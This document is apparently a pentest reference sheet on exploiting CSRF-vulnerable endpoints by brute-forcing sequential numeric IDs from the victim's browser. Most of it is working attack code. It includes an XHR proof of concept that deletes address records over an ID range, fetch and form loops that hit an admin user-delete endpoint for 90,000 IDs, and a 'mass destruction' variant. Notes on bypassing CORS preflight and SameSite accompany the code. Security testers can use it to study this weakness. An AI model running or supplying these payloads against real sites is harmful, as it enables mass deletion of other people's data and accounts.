# CSRF with Sequential Numeric ID Enumeration

When CSRF-vulnerable endpoint requires user-specific numeric parameter and ID space is sequential and bounded, JavaScript running in victim's browser can brute-force entire range. Defeats "CSRF token not needed because ID is unpredictable" assumption when ID space is small enough to enumerate.

Variants:
1. **XHR loop brute-force** — fire N parallel requests across sequential ID space
2. **Form loop** — dynamically create and submit multiple forms
3. **Mass destruction** — enumerate all IDs to delete all resources

---

## Identifying Vulnerable Endpoint

```http
POST /MySettings/DeleteAddress?addressId=14502 HTTP/1.1
Host: target.com
Content-Type: application/json; charset=utf-8
X-Requested-With: XMLHttpRequest
Cookie: [victim cookies]

{}
```

No CSRF token in headers or body. `X-Requested-With` header set but not enforced server-side.

---

## Variant 1: XHR Brute-Force Loop

```html
<html>
<script>
function submitRequest(id) {
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "https://target.com/MySettings/DeleteAddress?addressId=" + id, true);
  xhr.setRequestHeader("Accept", "*/*");
  xhr.setRequestHeader("Content-Type", "application/json; charset=utf-8");
  xhr.withCredentials = true;
  var body = "{}";
  var aBody = new Uint8Array(body.length);
  for (var i = 0; i < aBody.length; i++)
    aBody[i] = body.charCodeAt(i);
  xhr.send(new Blob([aBody]));
}

for (var i = 14400; i < 14510; i++) {
  submitRequest(i);
}
</script>
</html>
```

### Fetch-based alternative

```javascript
for (let id = 10000; id <= 99999; id++) {
  fetch('https://target.com/admin/users/delete', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: `user_id=${id}`
  });
}
```

---

## Variant 2: Form Loop (Browser Restricted)

```javascript
for (let id = 10000; id <= 99999; id++) {
  let form = document.createElement('form');
  form.action = 'https://target.com/admin/users/delete';
  form.method = 'POST';
  let input = document.createElement('input');
  input.name = 'user_id';
  input.value = id;
  form.appendChild(input);
  document.body.appendChild(form);
  form.submit();
}
```

Use `fetch()` with `credentials: 'include'` instead if endpoint accepts cross-origin requests. Form-based variant is less reliable due to browser throttling.

---

## Variant 3: Mass Destruction via Full ID Space Enumeration

```javascript
for (let id = 10000; id <= 99999; id++) {
  fetch('https://target.com/admin/users/delete', {
    method: 'POST',
    credentials: 'include',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: `user_id=${id}`
  });
}
```

Platform-wide destructive impact beyond single victim's resources.

---

## Reconnaissance

```bash
# Identify CSRF-unprotected endpoints with sequential/numeric parameters
# Check if X-Requested-With or other custom headers are actually enforced server-side
# Test: remove CSRF tokens, Origin/Referer headers — does the request still succeed?

# Assess the ID space:
# - Sequential integers with small range → brute-forceable
# - Create test account and observe ID assignment pattern to estimate victim's range
# - Check API responses, error messages, or JS bundles for ID exposure
# - If IDs are UUIDs/random with large entropy, brute force is impractical
#   → escalate as medium CSRF (low exploitability) rather than attempting enumeration
```

## Testing Checklist

1. Capture state-changing request (delete, update, assign roles)
2. Remove CSRF token from request — does it still succeed?
3. Test from different browser session/origin
4. Examine user/object IDs: sequential numeric? Predictable pattern?
5. If IDs not exposed in app, check API responses, error messages, or JS bundles
6. Build CSRF PoC targeting range of predictable IDs

## Notes

- `Content-Type: application/json` with `Blob` encoding avoids CORS preflight in some configurations
- Range can be estimated by creating test account and observing ID assignment pattern
- Modern browsers with strict SameSite=Lax cookies may block this unless request is triggered from top-level navigation
- Inconsistent CSRF protection to look for: DELETE endpoints missing tokens while POST endpoints have them
